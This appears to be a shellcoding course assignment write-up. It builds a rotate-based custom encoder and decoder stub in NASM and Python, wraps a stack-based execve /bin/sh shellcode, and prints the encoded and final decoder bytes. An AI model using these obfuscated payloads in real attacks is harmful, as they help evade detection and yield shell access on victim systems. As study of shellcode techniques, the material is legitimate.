# Assignment #4: Custom Encoder
## Assignment
* Create a custom encoding scheme like the “Insertion Encoder” we showed you
* PoC with using execve-­stack as the shellcode to encode with your schema and execute	

## Strategy
Main point of our encoder will be the rotate instruction, which does a circular bitshift in a register.
* Encoding will use the ror instruction, also rotating right
* Decoding will use the rol instruction, also rotating left

Both instructions accept a counter, how often should this rotation happen to the register. We will use this as additional obfuscation layer: En- and Decoding will occour in a loop (counting down from the shellcode length), we will use this decrementing loop-counter as input for the rotate operation.

## Solution
### Decoder
Okay, lets start with the implementation of our "decrement-rotate" Encoder:

```asm
	;### Decrement-Rotate-Decoder ###

	jmp short call_decoder	;jmp-call-pop method

decoder:
	pop esi			;esi now contains address off shellcode
	xor ecx,ecx
	mov cl,29		;Shellcode length (=counter for loop) <== CHANGEME
	
decode:
	rol byte [esi],cl
	inc esi
	loop decode
	jmp short shellcode	;pass execution to shellcode

call_decoder:
	call decoder
	shellcode: db 0x89,0x0c,0x16,0xc2,0xdd,0xff,0xff,0xff,0x08,0x18,0x7c,0xcb,0xb9,0x68,0x04,0x4d,0x43,0xf2,0x4c,0x5a,0x37,0x89,0xc7,0xc4,0x4e,0x13,0x5a,0x73,0x40

```
The encoded Shellcode has to placed at the shellcode marker on the bottom, its address in memory is determined with the jmp-call-pop technique. The length of the shellcode has to be entered as loop start value. Than the program simply iterates over the shellcode bytes and rotates them (decreasing often). Finally it gives control to the decoded shellcode.

### Encoder
The decoder code can easily changed to an encoder by replacing rol with ror and adding an output routine instead of giving control to the shellcode. Nevertheless we use the following python encoding routien to generate the encoded shellcode:

```python
shellcode = ("\x31\xc0\xb0\x0b\xbb\xff\xff\xff\x01\x81\xe3\x2f\x73\x68\x02\x53\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xcd\x80")

sc_length = len(bytearray(shellcode))
rotate_counter = sc_length % 256

print 'Len: %d' % sc_length
print 'rotate_counter: %d' % rotate_counter

encoded = ""
encoded2 = ""

print 'Encoded shellcode ...'

#ror from https://gist.github.com/c633/a7a5cde5ce1b679d3c0a

ror = lambda val, r_bits, max_bits: \
	((val & (2**max_bits-1)) >> r_bits%max_bits) | \
	(val << (max_bits-(r_bits%max_bits)) & (2**max_bits-1))


for x in bytearray(shellcode) :
	# ror-encoding
	y = ror(x,rotate_counter,8)
	rotate_counter -= 1
	encoded += '\\x'
	encoded += '%02x' % y

	encoded2 += '0x'
	encoded2 += '%02x,' %y


print encoded

print encoded2
```

### Payload
We use this simple stack-based execve shellcode:

```asm
	;execve (11) to spawn /bin/sh
	xor eax,eax
	mov al,11		;syscall=11 for execve
	
	mov ebx, 0x01ffffff
	and ebx, 0x0268732f	;AND generates Nullbyte
	push ebx
	push 0x6e69622f		;Rest of  /bin/sh
	mov ebx,esp

	xor ecx,ecx		; no argv
	xor edx,edx		; no envp
	int 0x80		; run syscall
```
There is no nullword pushed onto the stack, the needed nullbyte is generated with an AND instruction. Letting argv and envp be zero saves space and works in our enviroment.

## Test
So for testing we have the following high level procedure:
1. Generating payload bytes
2. Encoding payload bytes with python
3. Inserting encoded payload bytes in decoder and generate decoder bytes
4. Put in c programm, compile and execute

### Generating payload bytes

This phase in well known from the previous assignments. We use nasm, ld and objdump to generate the bytes:

```
sebi@slae:~/04_decoder$ nasm -f elf32 -o execve-stack.o execve-stack.asm 
sebi@slae:~/04_decoder$ ld -m elf_i386 -o execve-stack execve-stack.o
sebi@slae:~/04_decoder$ objdump -d execve-stack | grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-8 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\x/g'|paste -d '' -s |sed 's/^/"/'|sed 's/$/"/g'
"\x31\xc0\xb0\x0b\xbb\xff\xff\xff\x01\x81\xe3\x2f\x73\x68\x02\x53\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xcd\x80"
sebi@slae:~/04_decoder$ 
```

### Encoding Payload bytes with Python
We place the generated payload bytes in the shellcode place in the above presented python encoder and execute it:

```
sebi@slae:~/04_decoder$ ./04_encoder.py 
Len: 29
rotate_counter: 29
Encoded shellcode ...
\x89\x0c\x16\xc2\xdd\xff\xff\xff\x08\x18\x7c\xcb\xb9\x68\x04\x4d\x43\xf2\x4c\x5a\x37\x89\xc7\xc4\x4e\x13\x5a\x73\x40
0x89,0x0c,0x16,0xc2,0xdd,0xff,0xff,0xff,0x08,0x18,0x7c,0xcb,0xb9,0x68,0x04,0x4d,0x43,0xf2,0x4c,0x5a,0x37,0x89,0xc7,0xc4,0x4e,0x13,0x5a,0x73,0x40,
```

### Generating decoder bytes

We place the encoded shellcode bytes in the shellcode part of our above presented decoder and use nasm, ld and objdump to generate the bytes:

```
sebi@slae:~/04_decoder$ nasm -f elf32 -o 04_decoder.o 04_decoder.asm 
sebi@slae:~/04_decoder$ ld -m elf_i386 -o 04_decoder 04_decoder.o
sebi@slae:~/04_decoder$ objdump -d 04_decoder | grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-8 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\x/g'|paste -d '' -s |sed 's/^/"/'|sed 's/$/"/g'
"\xeb\x0c\x5e\x31\xc9\xb1\x1d\xd2\x06\x46\xe2\xfb\xeb\x05\xe8\xef\xff\xff\xff\x89\x0c\x16\xc2\xdd\xff\xff\xff\x08\x18\x7c\xcb\xb9\x68\x04\x4d\x43\xf2\x4c\x5a\x37\x89\xc7\xc4\x4e\x13\x5a\x73\x40"
```

### Test in c programm

This part is similar to the previous assignment: Copy Shellcode bytes, compile and run:

![shell proof](images/04_decoder/shell.png)

It works as expected :)

All files can be found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/04_decoder).
